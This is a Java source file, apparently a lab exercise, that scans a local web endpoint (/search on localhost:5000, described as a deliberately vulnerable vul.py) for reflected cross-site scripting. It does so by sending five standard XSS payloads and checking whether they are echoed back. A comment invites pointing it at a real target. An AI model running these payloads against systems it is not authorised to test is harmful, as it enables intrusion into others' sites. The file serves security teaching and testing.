import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
public class Task12 {
// Common XSS Payloads for Testing
private static final String[] XSS_PAYLOADS = {
"<script>alert('XSS')</script>",
"\" onmouseover=\"alert('XSS')",
"'><script>alert('XSS')</script>",
"<img src=x onerror=alert('XSS')>",
"<svg onload=alert('XSS')>"
};
public static void main(String[] args) {
		String targetUrl = "http://localhost:5000"; // Change this to test a real target
		for (String payload : XSS_PAYLOADS) {
try {
String encodedPayload = URLEncoder.encode(payload, "UTF-8");
				// Target the vulnerable endpoint in vul.py which expects a 'query' parameter at /search
				String testUrl = targetUrl;
				if (!testUrl.endsWith("/")) {
					testUrl = testUrl + "/";
				}
				testUrl = testUrl + "search?query=" + encodedPayload;
String response = sendRequest(testUrl);
if (response.contains(payload)) {
System.out.println("[!] Potential XSS Vulnerability Found at: " + testUrl);
} else {
System.out.println("[+] No XSS detected for: " + testUrl);
}
} catch (Exception e) {
System.out.println("Error testing payload: " + payload);
e.printStackTrace();
}
}
}
// Send an HTTP request to test for XSS
private static String sendRequest(String targetUrl) throws Exception {
		URL url = new URL(targetUrl);
		HttpURLConnection conn = (HttpURLConnection) url.openConnection();
		conn.setRequestMethod("GET");
		conn.setInstanceFollowRedirects(true);

		int status = conn.getResponseCode();
		java.io.InputStream is = (status >= 200 && status < 400) ? conn.getInputStream() : conn.getErrorStream();
		if (is == null) {
			return "";
		}
		try (BufferedReader reader = new BufferedReader(new InputStreamReader(is))) {
			StringBuilder response = new StringBuilder();
			String line;
			while ((line = reader.readLine()) != null) {
				response.append(line);
				response.append('\n');
			}
			return response.toString();
		}
}
}